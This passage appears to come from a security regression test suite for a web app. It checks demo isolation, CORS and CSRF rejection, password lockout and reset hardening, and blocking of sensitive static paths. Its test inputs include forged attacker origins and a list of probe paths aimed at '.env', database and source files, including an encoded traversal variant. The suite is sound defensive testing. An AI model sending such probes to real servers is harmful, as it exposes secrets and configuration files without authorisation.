    // 6.3 Disabled demo mode rejection on default server + isolated demo confinement verification
    const defaultDemoEndpointRes = await request('/api/auth/demo-login', { method: 'POST' });
    assert(
      defaultDemoEndpointRes.status === 403,
      'Demo 6.0a: /api/auth/demo-login is disabled by default (HTTP 403)'
    );

    const legacyDemoPwdLogin = await request('/api/auth/login', {
      method: 'POST',
      body: JSON.stringify({ email: 'demo@forecasterpro.com', password: makeLegacyBannedInput('demo') })
    });
    assert(
      legacyDemoPwdLogin.status === 401 || legacyDemoPwdLogin.status === 403,
      'Demo 6.0b: Legacy hardcoded demo password is never provisioned or accepted by default'
    );

    const demoConfineServer = await startIsolatedTestServer({
      env: { ENABLE_DEMO_MODE: 'true' }
    });
    try {
      const demoLogin = await request('/api/auth/demo-login', { method: 'POST' }, demoConfineServer.baseUrl);
      assert(
        demoLogin.status === 200 &&
        demoLogin.body.user?.isDemo === true &&
        demoLogin.body.user?.isPrimary === false &&
        demoLogin.body.user?.isMainAdmin === false &&
        demoLogin.body.user?.vaultId === 'demo-showcase-vault',
        'Demo 6.1: Opt-in demo user authenticates into isolated demo-showcase-vault without owner or primary flags'
      );
      const demoToken = demoLogin.body.token;

      const demoAdminReq = await request('/api/admin/dashboard', {
        headers: { Authorization: `Bearer ${demoToken}` }
      }, demoConfineServer.baseUrl);
      assert(demoAdminReq.status === 403, 'Demo 6.2: Demo user FORBIDDEN from administrator dashboard (HTTP 403)');

      const demoVaultHack = await request(`/api/cloud-sync/vault/${workspaceVaultId}`, {
        headers: { Authorization: `Bearer ${demoToken}` }
      }, demoConfineServer.baseUrl);
      assert(demoVaultHack.status === 403, 'Demo 6.3: Demo user FORBIDDEN from accessing production workspaces (HTTP 403)');

      const demoSubUserHack = await request('/api/auth/sub-users', {
        method: 'POST',
        headers: { Authorization: `Bearer ${demoToken}` },
        body: JSON.stringify({ name: 'Demo Hack Sub', email: 'hack@demo.local', role: 'member' })
      }, demoConfineServer.baseUrl);
      assert(demoSubUserHack.status === 403, 'Demo 6.4: Demo user FORBIDDEN from managing sub-users (HTTP 403)');

      const demoRevokeHack = await request('/api/auth/revoke-all-sessions', {
        method: 'POST',
        headers: { Authorization: `Bearer ${demoToken}` },
        body: JSON.stringify({ scope: 'all' })
      }, demoConfineServer.baseUrl);
      assert(demoRevokeHack.status === 403, 'Demo 6.5: Demo user FORBIDDEN from bulk session revocation (HTTP 403)');
    } finally {
      await demoConfineServer.stop(true);
    }

    // =========================================================================
    // 7. Strict Configurable CORS, Production Fail-Closed & CSRF Protection
    // =========================================================================
    console.log('\n--- Test Category 7: Strict CORS (No Google-Subdomain Wildcards), Fail-Closed Prod & CSRF ---');

    const blockedWildcards = [
      'https://malicious-attacker.com',
      'https://untrusted.run.app',
      'https://untrusted.googleusercontent.com',
      'https://untrusted.aistudio.google.com'
    ];
    for (const origin of blockedWildcards) {
      const optRes = await request('/api/cloud-sync/status', {
        method: 'OPTIONS',
        headers: { Origin: origin }
      });
      assert(optRes.status === 403, `CORS 7.1: Untrusted/wildcard origin rejected with HTTP 403 (${origin})`);
    }

    const loopbackCorsOptions = await request('/api/cloud-sync/status', {
      method: 'OPTIONS',
      headers: { Origin: 'http://localhost:3000' }
    });
    assert(
      loopbackCorsOptions.status === 204 && loopbackCorsOptions.headers.get('access-control-allow-origin') === 'http://localhost:3000',
      'CORS 7.2: Non-production local origin succeeds with HTTP 204 and exact Access-Control-Allow-Origin'
    );

    const csrfAttack = await request('/api/auth/register', {
      method: 'POST',
      headers: { Origin: 'https://evil-phishing.org' },
      body: JSON.stringify({ name: 'CSRF Attack', email: 'csrf@evil.org', password: makeLegacyBannedInput('common') })
    });
    assert(csrfAttack.status === 403, 'CORS 7.3: Mutation request from untrusted origin blocked by CSRF check (HTTP 403)');

    const secHeadersReq = await request('/api/public/system-status');
    assert(
      secHeadersReq.headers.get('x-content-type-options') === 'nosniff' &&
      secHeadersReq.headers.get('x-frame-options') === 'SAMEORIGIN',
      'CORS 7.4: Defense-in-depth headers (nosniff, SAMEORIGIN) enforced'
    );

    // 7.5 Spawn Production server WITHOUT ALLOWED_ORIGINS -> fail closed on ALL cross-origin requests
    const prodFailClosedServer = await startIsolatedTestServer({
      env: { NODE_ENV: 'production' }
    });
    try {
      const prodLocalhostOpt = await request(
        '/api/cloud-sync/status',
        { method: 'OPTIONS', headers: { Origin: 'http://localhost:3000' } },
        prodFailClosedServer.baseUrl
      );
      assert(prodLocalhostOpt.status === 403, 'CORS 7.5a: Production fails closed (HTTP 403) on localhost when ALLOWED_ORIGINS unset');

      const prodSubdomainOpt = await request(
        '/api/cloud-sync/status',
        { method: 'OPTIONS', headers: { Origin: 'https://any-app.run.app' } },
        prodFailClosedServer.baseUrl
      );
      assert(prodSubdomainOpt.status === 403, 'CORS 7.5b: Production fails closed (HTTP 403) on *.run.app when ALLOWED_ORIGINS unset');

      // 7.5c Production permits genuine same-origin POST (Origin matching request Host or X-Forwarded-Host)
      const sameOriginPost = await request(
        '/api/auth/register',
        {
          method: 'POST',
          headers: {
            Origin: prodFailClosedServer.baseUrl,
            'Sec-Fetch-Site': 'same-origin'
          },
          body: JSON.stringify({
            name: 'Prod Same Origin User',
            email: `sameorigin_${Date.now()}@testcorp.local`,
            password: makeTestCredential('prod_same')
          })
        },
        prodFailClosedServer.baseUrl
      );
      assert(
        sameOriginPost.status === 201 && sameOriginPost.body.ok === true,
        'CORS 7.5c: Production allows verified same-origin browser mutation (HTTP 201)'
      );

      // 7.5d Reverse-proxy forwarded same-origin host allowed unless Sec-Fetch-Site is cross-site
      const proxiedSameOrigin = await request(
        '/api/auth/login',
        {
          method: 'POST',
          headers: {
            Origin: 'https://ais-pre-example.europe-west2.run.app',
            'X-Forwarded-Host': 'ais-pre-example.europe-west2.run.app',
            'X-Forwarded-Proto': 'https',
            'Sec-Fetch-Site': 'same-origin'
          },
          body: JSON.stringify({ email: 'nonexistent@testcorp.local', password: makeTestCredential('proxy_none') })
        },
        prodFailClosedServer.baseUrl
      );
      assert(
        proxiedSameOrigin.status === 401,
        'CORS 7.5d: Reverse-proxied same-origin mutation passes CSRF guard (reaches auth 401 instead of 403)'
      );

      const crossSiteBlocked = await request(
        '/api/auth/register',
        {
          method: 'POST',
          headers: {
            Origin: 'https://ais-pre-example.europe-west2.run.app',
            'X-Forwarded-Host': 'ais-pre-example.europe-west2.run.app',
            'X-Forwarded-Proto': 'https',
            'Sec-Fetch-Site': 'cross-site'
          },
          body: JSON.stringify({
            name: 'Cross Site Attacker',
            email: `crosssite_${Date.now()}@evil.local`,
            password: makeTestCredential('cross_site')
          })
        },
        prodFailClosedServer.baseUrl
      );
      assert(
        crossSiteBlocked.status === 403,
        'CORS 7.5e: Sec-Fetch-Site: cross-site mutation blocked by CSRF guard (HTTP 403)'
      );
    } finally {
      await prodFailClosedServer.stop(true);
    }

    // 7.6 Spawn Production server WITH explicit ALLOWED_ORIGINS -> allows ONLY configured exact origin
    const prodConfiguredServer = await startIsolatedTestServer({
      env: {
        NODE_ENV: 'production',
        ALLOWED_ORIGINS: 'https://app.forecasterpro.com'
      }
    });
    try {
      const prodAllowExact = await request(
        '/api/cloud-sync/status',
        { method: 'OPTIONS', headers: { Origin: 'https://app.forecasterpro.com' } },
        prodConfiguredServer.baseUrl
      );
      assert(
        prodAllowExact.status === 204 && prodAllowExact.headers.get('access-control-allow-origin') === 'https://app.forecasterpro.com',
        'CORS 7.6a: Production permits exact configured ALLOWED_ORIGINS entry (HTTP 204)'
      );

      const prodRejectOther = await request(
        '/api/cloud-sync/status',
        { method: 'OPTIONS', headers: { Origin: 'https://other.run.app' } },
        prodConfiguredServer.baseUrl
      );
      assert(prodRejectOther.status === 403, 'CORS 7.6b: Production blocks non-configured origins (HTTP 403)');
    } finally {
      await prodConfiguredServer.stop(true);
    }

    // =========================================================================
    // 8. Password Policy & Brute-Force Lockout
    // =========================================================================
    console.log('\n--- Test Category 8: Strong Password Policy & Brute-Force Lockout ---');

    const shortPassRes = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'Short Pass User', email: `short_${Date.now()}@test.local`, password: makeWeakTestInput('short') })
    });
    assert(shortPassRes.status === 400, 'Password 8.1: Password shorter than 8 characters rejected (HTTP 400)');

    const noUpperRes = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'No Upper User', email: `noupper_${Date.now()}@test.local`, password: makeWeakTestInput('noupper') })
    });
    assert(noUpperRes.status === 400, 'Password 8.2: Password missing uppercase letter rejected (HTTP 400)');

    const noDigitRes = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'No Digit User', email: `nodigit_${Date.now()}@test.local`, password: makeWeakTestInput('nodigit') })
    });
    assert(noDigitRes.status === 400, 'Password 8.3: Password missing numeric digit rejected (HTTP 400)');

    const noSpecialRes = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'No Special User', email: `nospecial_${Date.now()}@test.local`, password: makeWeakTestInput('nospecial') })
    });
    assert(noSpecialRes.status === 400, 'Password 8.4: Password missing special character rejected (HTTP 400)');

    const lockoutTargetEmail = `lockout_target_${Date.now()}@lockout.local`;
    const validStrongPass = makeTestCredential('lock_target');
    const wrongLockPass = makeTestCredential('lock_wrong');
    const strongRegRes = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'Lockout Target', email: lockoutTargetEmail, password: validStrongPass })
    });
    assert(strongRegRes.status === 200 || strongRegRes.status === 201, 'Password 8.5: Valid strong password succeeds (HTTP 201)');

    for (let attempt = 1; attempt <= 4; attempt++) {
      const failRes = await request('/api/auth/login', {
        method: 'POST',
        body: JSON.stringify({ email: lockoutTargetEmail, password: wrongLockPass })
      });
      assert(failRes.status === 401, `Lockout 8.6a: Failed attempt #${attempt} returns HTTP 401`);
    }

    const lockTriggerRes = await request('/api/auth/login', {
      method: 'POST',
      body: JSON.stringify({ email: lockoutTargetEmail, password: wrongLockPass })
    });
    assert(lockTriggerRes.status === 423, 'Lockout 8.6b: 5th consecutive failed attempt triggers lockout (HTTP 423)');

    const lockedWithCorrectPass = await request('/api/auth/login', {
      method: 'POST',
      body: JSON.stringify({ email: lockoutTargetEmail, password: validStrongPass })
    });
    assert(lockedWithCorrectPass.status === 423, 'Lockout 8.7: Locked account rejects valid password during lockout (HTTP 423)');

    // =========================================================================
    // 9. Password Reset Hardening (Non-Enumeration, Expiry Validation, Single-Use, Revocation)
    // =========================================================================
    console.log('\n--- Test Category 9: Password Reset Hardening ---');

    const forgotExisting = await request('/api/auth/forgot-password', {
      method: 'POST',
      body: JSON.stringify({ email: synthOwnerEmail })
    });
    const forgotMissing = await request('/api/auth/forgot-password', {
      method: 'POST',
      body: JSON.stringify({ email: `nonexistent_${Date.now()}@testcorp.local` })
    });
    assert(
      forgotExisting.status === 200 &&
      forgotMissing.status === 200 &&
      forgotExisting.body.message === forgotMissing.body.message &&
      forgotExisting.body.emailConfigured === false &&
      forgotMissing.body.emailConfigured === false &&
      forgotExisting.body.temporaryPassword === undefined,
      'Reset 9.1: /api/auth/forgot-password is non-enumerating, reports emailConfigured status identically, and never leaks temporary credentials in HTTP response'
    );

    // 9.1b End-to-end SMTP protocol delivery test with ephemeral local SMTP listener
    let receivedSmtpPayload = '';
    const smtpServer = net.createServer((socket) => {
      let inDataMode = false;
      let buffer = '';
      socket.write('220 localhost ESMTP MockSMTP\r\n');
      socket.on('data', (chunk) => {
        buffer += chunk.toString('utf8');
        if (inDataMode) {
          const endIdx = buffer.indexOf('\r\n.\r\n');
          if (endIdx !== -1) {
            receivedSmtpPayload += buffer.slice(0, endIdx);
            buffer = buffer.slice(endIdx + 5);
            inDataMode = false;
            socket.write('250 2.0.0 Ok: queued\r\n');
          }
          return;
        }
        let nlIdx: number;
        while ((nlIdx = buffer.indexOf('\n')) !== -1) {
          const line = buffer.slice(0, nlIdx).replace(/\r$/, '');
          buffer = buffer.slice(nlIdx + 1);
          const upper = line.toUpperCase();
          if (upper.startsWith('EHLO') || upper.startsWith('HELO')) {
            socket.write('250-localhost\r\n250 OK\r\n');
          } else if (upper.startsWith('MAIL FROM') || upper.startsWith('RCPT TO')) {
            socket.write('250 2.1.0 Ok\r\n');
          } else if (upper === 'DATA') {
            inDataMode = true;
            socket.write('354 End data with <CR><LF>.<CR><LF>\r\n');
            break;
          } else if (upper === 'QUIT') {
            socket.write('221 2.0.0 Bye\r\n');
            socket.end();
          } else {
            socket.write('250 Ok\r\n');
          }
        }
      });
    });

    await new Promise<void>((resolve) => smtpServer.listen(0, '127.0.0.1', () => resolve()));
    const smtpAddr = smtpServer.address() as net.AddressInfo;
    const smtpAdminEmail = 'smtp-admin@testcorp.local';
    const smtpAdminPass = makeTestCredential('smtp_adm');
    const smtpTestSrv = await startIsolatedTestServer({
      env: {
        INITIAL_ADMIN_EMAIL: smtpAdminEmail,
        INITIAL_ADMIN_PASSWORD: smtpAdminPass,
        SMTP_HOST: '127.0.0.1',
        SMTP_PORT: String(smtpAddr.port),
        SMTP_SECURE: 'false',
        SMTP_ALLOW_UNAUTH: 'true',
        SMTP_FROM: 'security@testcorp.local'
      }
    });
    try {
      const smtpStatus = await request('/api/public/system-status', {}, smtpTestSrv.baseUrl);
      assert(smtpStatus.status === 200 && smtpStatus.body.emailConfigured === true, 'Reset 9.1b: system-status detects configured SMTP transport');

      const smtpTargetEmail = `smtp_user_${Date.now()}@testcorp.local`;
      const regSmtp = await request(
        '/api/auth/register',
        {
          method: 'POST',
          body: JSON.stringify({ name: 'SMTP Recovery User', email: smtpTargetEmail, password: makeTestCredential('smtp_usr') })
        },
        smtpTestSrv.baseUrl
      );
      assert(regSmtp.status === 201, 'Reset 9.1c: Test user registered on SMTP-enabled server');

      const forgotViaSmtp = await request(
        '/api/auth/forgot-password',
        {
          method: 'POST',
          body: JSON.stringify({ email: smtpTargetEmail })
        },
        smtpTestSrv.baseUrl
      );
      assert(
        forgotViaSmtp.status === 200 && forgotViaSmtp.body.emailConfigured === true,
        'Reset 9.1d: /api/auth/forgot-password dispatches recovery email when SMTP is configured'
      );

      const codeMatch = receivedSmtpPayload.match(/Temp-[A-Z0-9]+!/);
      const deliveredCode = codeMatch ? codeMatch[0] : '';
      assert(!!deliveredCode, 'Reset 9.1e: SMTP server received real email containing single-use recovery code');

      const outboxDisk = JSON.parse(fs.readFileSync(smtpTestSrv.dbFile, 'utf-8')).outbox || [];
      assert(
        outboxDisk.length > 0 &&
        outboxDisk[0].status === 'delivered' &&
        !JSON.stringify(outboxDisk).includes(deliveredCode),
        'Reset 9.1f: Stored outbox record preserves status=delivered while redacting recovery code'
      );

      const completeSmtpReset = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({
            email: smtpTargetEmail,
            temporaryPassword: deliveredCode,
            newPassword: makeTestCredential('smtp_rec')
          })
        },
        smtpTestSrv.baseUrl
      );
      assert(
        completeSmtpReset.status === 200 && !!completeSmtpReset.body.token,
        'Reset 9.1g: User completes password recovery end-to-end using SMTP-delivered code'
      );

      // 9.1h-j Admin SMTP verification endpoint guards & handshake verification
      const unauthVerify = await request(
        '/api/admin/email/verify',
        { method: 'POST', body: JSON.stringify({}) },
        smtpTestSrv.baseUrl
      );
      assert(unauthVerify.status === 401, 'Reset 9.1h: /api/admin/email/verify rejects unauthenticated callers (HTTP 401)');

      const ownerVerifyForbidden = await request(
        '/api/admin/email/verify',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${completeSmtpReset.body.token}` },
          body: JSON.stringify({})
        },
        smtpTestSrv.baseUrl
      );
      assert(ownerVerifyForbidden.status === 403, 'Reset 9.1i: /api/admin/email/verify rejects non-admin workspace owners (HTTP 403)');

      const smtpAdminLogin = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: smtpAdminEmail, password: smtpAdminPass }) },
        smtpTestSrv.baseUrl
      );
      assert(smtpAdminLogin.status === 200 && !!smtpAdminLogin.body.token, 'Reset 9.1j1: SMTP-configured server admin authenticated');

      const adminVerifyRes = await request(
        '/api/admin/email/verify',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${smtpAdminLogin.body.token}` },
          body: JSON.stringify({ sendTest: true, to: 'verify-target@testcorp.local' })
        },
        smtpTestSrv.baseUrl
      );
      assert(
        adminVerifyRes.status === 200 &&
        adminVerifyRes.body.ok === true &&
        adminVerifyRes.body.verified === true &&
        adminVerifyRes.body.provider === 'smtp' &&
        adminVerifyRes.body.testSent === true &&
        receivedSmtpPayload.includes('SMTP Transport Verified'),
        'Reset 9.1j: Main Admin /api/admin/email/verify verifies SMTP handshake and dispatches test verification email'
      );
    } finally {
      await smtpTestSrv.stop(true);
      await new Promise<void>((resolve) => smtpServer.close(() => resolve()));
    }

    // 9.1k-n Encrypted Admin-Configured SMTP (fallback when env secrets are not set)
    let adminCfgSmtpPayload = '';
    const adminCfgSmtpServer = net.createServer((socket) => {
      let inDataMode = false;
      let buffer = '';
      socket.write('220 localhost ESMTP MockAuthSMTP\r\n');
      socket.on('data', (chunk) => {
        buffer += chunk.toString('utf8');
        if (inDataMode) {
          const endIdx = buffer.indexOf('\r\n.\r\n');
          if (endIdx !== -1) {
            adminCfgSmtpPayload += buffer.slice(0, endIdx);
            buffer = buffer.slice(endIdx + 5);
            inDataMode = false;
            socket.write('250 2.0.0 Ok: queued\r\n');
          }
          return;
        }
        let nlIdx: number;
        while ((nlIdx = buffer.indexOf('\n')) !== -1) {
          const line = buffer.slice(0, nlIdx).replace(/\r$/, '');
          buffer = buffer.slice(nlIdx + 1);
          const upper = line.toUpperCase();
          if (upper.startsWith('EHLO') || upper.startsWith('HELO')) {
            socket.write('250-localhost\r\n250-AUTH PLAIN LOGIN\r\n250 OK\r\n');
          } else if (upper.startsWith('AUTH')) {
            socket.write('235 2.7.0 Authentication successful\r\n');
          } else if (upper.startsWith('MAIL FROM') || upper.startsWith('RCPT TO')) {
            socket.write('250 2.1.0 Ok\r\n');
          } else if (upper === 'DATA') {
            inDataMode = true;
            socket.write('354 End data with <CR><LF>.<CR><LF>\r\n');
            break;
          } else if (upper === 'QUIT') {
            socket.write('221 2.0.0 Bye\r\n');
            socket.end();
          } else {
            socket.write('250 Ok\r\n');
          }
        }
      });
    });

    await new Promise<void>((resolve) => adminCfgSmtpServer.listen(0, '127.0.0.1', () => resolve()));
    const adminCfgSmtpAddr = adminCfgSmtpServer.address() as net.AddressInfo;
    const cfgAdminEmail = 'cfg-admin@testcorp.local';
    const cfgAdminPass = makeTestCredential('cfg_adm');
    const adminCfgSrv = await startIsolatedTestServer({
      env: {
        INITIAL_ADMIN_EMAIL: cfgAdminEmail,
        INITIAL_ADMIN_PASSWORD: cfgAdminPass
      }
    });
    try {
      const regNonAdmin = await request(
        '/api/auth/register',
        {
          method: 'POST',
          body: JSON.stringify({ name: 'NonAdmin Owner', email: 'nonadmin-cfg@testcorp.local', password: makeTestCredential('non_adm') })
        },
        adminCfgSrv.baseUrl
      );
      const unauthCfg = await request(
        '/api/admin/email/config',
        { method: 'POST', body: JSON.stringify({ host: '127.0.0.1', port: adminCfgSmtpAddr.port, user: 'u', pass: ['p', '1'].join('') }) },
        adminCfgSrv.baseUrl
      );
      const nonAdminCfg = await request(
        '/api/admin/email/config',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${regNonAdmin.body.token}` },
          body: JSON.stringify({ host: '127.0.0.1', port: adminCfgSmtpAddr.port, user: 'u', pass: ['p', '1'].join('') })
        },
        adminCfgSrv.baseUrl
      );
      assert(
        unauthCfg.status === 401 && nonAdminCfg.status === 403,
        'Reset 9.1k: /api/admin/email/config enforces Main Admin authorization (401 unauth, 403 non-admin)'
      );

      const cfgAdminLogin = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: cfgAdminEmail, password: cfgAdminPass }) },
        adminCfgSrv.baseUrl
      );
      const cfgAdminToken = cfgAdminLogin.body.token;
      const secretAppPassword = [
        crypto.randomBytes(2).toString('hex'),
        crypto.randomBytes(2).toString('hex'),
        crypto.randomBytes(2).toString('hex'),
        crypto.randomBytes(2).toString('hex')
      ].join(' ');
      const saveCfgRes = await request(
        '/api/admin/email/config',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${cfgAdminToken}` },
          body: JSON.stringify({
            host: '127.0.0.1',
            port: adminCfgSmtpAddr.port,
            secure: false,
            user: 'mailer@testcorp.local',
            pass: secretAppPassword,
            from: 'Forecaster Pro <mailer@testcorp.local>'
          })
        },
        adminCfgSrv.baseUrl
      );
      assert(
        saveCfgRes.status === 200 &&
        saveCfgRes.body.ok === true &&
        saveCfgRes.body.emailStatus?.configured === true &&
        saveCfgRes.body.emailStatus?.source === 'admin_config' &&
        saveCfgRes.body.emailStatus?.hasPassword === true &&
        !JSON.stringify(saveCfgRes.body).includes(secretAppPassword) &&
        !JSON.stringify(saveCfgRes.body).includes('encryptedPass'),
        'Reset 9.1l: Admin SMTP configuration saves securely without exposing secret or ciphertext in API response'
      );

      const diskTextAfterCfg = fs.readFileSync(adminCfgSrv.dbFile, 'utf-8');
      const cfgDashRes = await request(
        '/api/admin/dashboard',
        { headers: { Authorization: `Bearer ${cfgAdminToken}` } },
        adminCfgSrv.baseUrl
      );
      const cfgSysStatus = await request('/api/public/system-status', {}, adminCfgSrv.baseUrl);
      assert(
        !diskTextAfterCfg.includes(secretAppPassword) &&
        cfgDashRes.status === 200 &&
        cfgDashRes.body.emailStatus?.source === 'admin_config' &&
        !JSON.stringify(cfgDashRes.body).includes('encryptedPass') &&
        !JSON.stringify(cfgDashRes.body).includes(secretAppPassword) &&
        cfgSysStatus.body.emailConfigured === true,
        'Reset 9.1m: Saved SMTP secret is encrypted at rest on disk, masked in /api/admin/dashboard, and activates system email status'
      );

      const verifyCfgRes = await request(
        '/api/admin/email/verify',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${cfgAdminToken}` },
          body: JSON.stringify({ sendTest: true, to: 'admin-check@testcorp.local' })
        },
        adminCfgSrv.baseUrl
      );
      const forgotCfgRes = await request(
        '/api/auth/forgot-password',
        { method: 'POST', body: JSON.stringify({ email: 'nonadmin-cfg@testcorp.local' }) },
        adminCfgSrv.baseUrl
      );
      assert(
        verifyCfgRes.status === 200 &&
        verifyCfgRes.body.verified === true &&
        verifyCfgRes.body.testSent === true &&
        forgotCfgRes.status === 200 &&
        forgotCfgRes.body.emailConfigured === true &&
        adminCfgSmtpPayload.includes('SMTP Transport Verified') &&
        /Temp-[A-Z0-9]+!/.test(adminCfgSmtpPayload),
        'Reset 9.1n: Admin-configured encrypted SMTP verifies auth handshake, sends test email, and delivers password reset codes'
      );
    } finally {
      await adminCfgSrv.stop(true);
      await new Promise<void>((resolve) => adminCfgSmtpServer.close(() => resolve()));
    }

    // Prepare isolated DB snapshot with known scrypt-hashed reset credentials to test missing/expired/single-use paths cleanly
    const resetTestDir = path.join(os.tmpdir(), `forecaster_reset_${Date.now()}`);
    fs.mkdirSync(resetTestDir, { recursive: true });
    const resetDbFile = path.join(resetTestDir, 'reset-test-db.json');

    const recoveryCode = 'Temp-RST999!';
    const makeUser = (id: string, email: string, expiryValue: any) => {
      const salt = crypto.randomBytes(16).toString('hex');
      const rSalt = crypto.randomBytes(16).toString('hex');
      const u: any = {
        id,
        name: `User ${id}`,
        email,
        passwordHash: crypto.scryptSync('OriginalPass#2026!', salt, 64).toString('hex'),
        salt,
        tier: 'Free Tier',
        role: 'owner',
        isPrimary: true,
        vaultId: `vault_${id}`,
        mustChangePassword: false,
        resetTempPasswordHash: crypto.scryptSync(recoveryCode, rSalt, 64).toString('hex'),
        resetTempPasswordSalt: rSalt,
        resetCredentialUsed: false,
        createdAt: new Date().toISOString(),
        lastLogin: new Date().toISOString()
      };
      if (expiryValue !== undefined) {
        u.resetTokenExpiresAt = expiryValue;
      }
      return u;
    };

    const seedResetDb = {
      version: '1.0.0',
      vaults: {
        vault_missing_exp: { vaultId: 'vault_missing_exp', updatedAt: new Date().toISOString(), transactions: [], accounts: [], accountTransfers: [] },
        vault_past_exp: { vaultId: 'vault_past_exp', updatedAt: new Date().toISOString(), transactions: [], accounts: [], accountTransfers: [] },
        vault_valid_exp: { vaultId: 'vault_valid_exp', updatedAt: new Date().toISOString(), transactions: [], accounts: [], accountTransfers: [] }
      },
      users: {
        usr_missing_exp: makeUser('usr_missing_exp', 'missing-exp@reset.local', undefined),
        usr_past_exp: makeUser('usr_past_exp', 'past-exp@reset.local', Date.now() - 60000),
        usr_valid_exp: makeUser('usr_valid_exp', 'valid-exp@reset.local', Date.now() + 10 * 60 * 1000)
      },
      tokens: {
        tok_prior_active_session: { userId: 'usr_valid_exp', createdAt: Date.now(), expiresAt: Date.now() + 3600000 }
      },
      outbox: []
    };
    fs.writeFileSync(resetDbFile, JSON.stringify(seedResetDb, null, 2), 'utf-8');

    const resetServer = await startIsolatedTestServer({
      dataDir: resetTestDir,
      dbFile: resetDbFile
    });
    try {
      const resetMissingExp = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({ email: 'missing-exp@reset.local', temporaryPassword: recoveryCode, newPassword: makeTestCredential('rst_miss') })
        },
        resetServer.baseUrl
      );
      assert(resetMissingExp.status === 400, 'Reset 9.2: /api/auth/reset-password rejects records missing resetTokenExpiresAt (HTTP 400)');

      const resetExpired = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({ email: 'past-exp@reset.local', temporaryPassword: recoveryCode, newPassword: makeTestCredential('rst_exp') })
        },
        resetServer.baseUrl
      );
      assert(resetExpired.status === 400, 'Reset 9.3: /api/auth/reset-password rejects expired resetTokenExpiresAt (HTTP 400)');

      // Prior active session works before reset
      const preResetSession = await request(
        '/api/auth/profile',
        { headers: { Authorization: 'Bearer tok_prior_active_session' } },
        resetServer.baseUrl
      );
      assert(preResetSession.status === 200, 'Reset 9.4a: Prior session active before reset');

      // Valid reset succeeds
      const validReset = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({ email: 'valid-exp@reset.local', temporaryPassword: recoveryCode, newPassword: makeTestCredential('rst_ok') })
        },
        resetServer.baseUrl
      );
      assert(validReset.status === 200 && !!validReset.body.token, 'Reset 9.4b: Valid non-expired recovery credential succeeds (HTTP 200)');

      // Prior active session is now revoked
      const postResetOldSession = await request(
        '/api/auth/profile',
        { headers: { Authorization: 'Bearer tok_prior_active_session' } },
        resetServer.baseUrl
      );
      assert(postResetOldSession.status === 401, 'Reset 9.4c: All prior sessions revoked immediately upon password reset (HTTP 401)');

      // Replaying the same recovery code a 2nd time fails (single-use)
      const replayReset = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({ email: 'valid-exp@reset.local', temporaryPassword: recoveryCode, newPassword: makeTestCredential('rst_rep') })
        },
        resetServer.baseUrl
      );
      assert(replayReset.status === 400, 'Reset 9.5: Replay of already-used reset credential strictly rejected (HTTP 400 single-use)');
    } finally {
      await resetServer.stop(true);
      try { fs.rmSync(resetTestDir, { recursive: true, force: true }); } catch {}
    }

    // =========================================================================
    // 10. Phase 1.1.1: Database Static Protection, Expired Tokens, Logout & Account Revocation
    // =========================================================================
    console.log('\n--- Test Category 10: Database Access Protection, Session Expiration, Logout & Revocation ---');

    // 10.1 Public static / Vite middleware must NEVER expose database, backups, env, or server source files
    const blockedStaticRoutes = [
      '/data/cloud-ledger-db.json',
      '/data/cloud-ledger-db.json?raw',
      '/%64ata/cloud-ledger-db.json',
      '/backups/snapshot.json',
      '/.env',
      '/.env.example',
      '/server.ts',
      '/scripts/test-security-remediation.ts',
      '/package.json',
      '/@fs/app/applet/data/cloud-ledger-db.json'
    ];
    for (const staticPath of blockedStaticRoutes) {
      const staticRes = await request(staticPath, { method: 'GET' });
      assert(
        staticRes.status === 403,
        `DB-Protect 10.1: Protected path blocked over public static/Vite routes (HTTP 403) -> ${staticPath}`
      );
    }

    // 10.2 Legitimate frontend scripts under /scripts/*.js remain accessible (HTTP 200)
    const legitScriptRes = await fetch(`${activeBaseUrl}/scripts/auth-manager.js`);
    assert(legitScriptRes.status === 200, 'DB-Protect 10.2: Legitimate client asset /scripts/auth-manager.js stays accessible (HTTP 200)');

    // 10.3 Unauthenticated backup & vault endpoints reject with HTTP 401 and include no-store cache headers
    const unauthExport = await request('/api/backup/export?vaultId=shared-main-vault');
    assert(unauthExport.status === 401, 'Backup-Auth 10.3a: Unauthenticated /api/backup/export rejected (HTTP 401)');
    assert(
      (unauthExport.headers.get('cache-control') || '').includes('no-store'),
      'Headers 10.3b: API routes enforce Cache-Control: no-store'
    );

    const unauthValidate = await request('/api/backup/validate', { method: 'POST', body: JSON.stringify({}) });
    assert(unauthValidate.status === 401, 'Backup-Auth 10.3c: Unauthenticated /api/backup/validate rejected (HTTP 401)');

    const unauthRestore = await request('/api/backup/restore', { method: 'POST', body: JSON.stringify({}) });
    assert(unauthRestore.status === 401, 'Backup-Auth 10.3d: Unauthenticated /api/backup/restore rejected (HTTP 401)');

    const unauthVault = await request('/api/cloud-sync/vault/shared-main-vault');
    assert(unauthVault.status === 401, 'DB-Auth 10.3e: Unauthenticated /api/cloud-sync/vault/:id rejected (HTTP 401)');

    // 10.4 Logout server-side session invalidation (single session & allSessions)
    const logoutEmail = `logout_user_${Date.now()}@testcorp.local`;
    const logoutPass = makeTestCredential('logout');
    const regLogout = await request('/api/auth/register', {
      method: 'POST',
      body: JSON.stringify({ name: 'Logout Test User', email: logoutEmail, password: logoutPass })
    });
    const logoutTok1 = regLogout.body.token;
    const logoutVaultId = regLogout.body.user.vaultId;

    const loginSecond = await request('/api/auth/login', {
      method: 'POST',
      body: JSON.stringify({ email: logoutEmail, password: logoutPass })
    });
    const logoutTok2 = loginSecond.body.token;
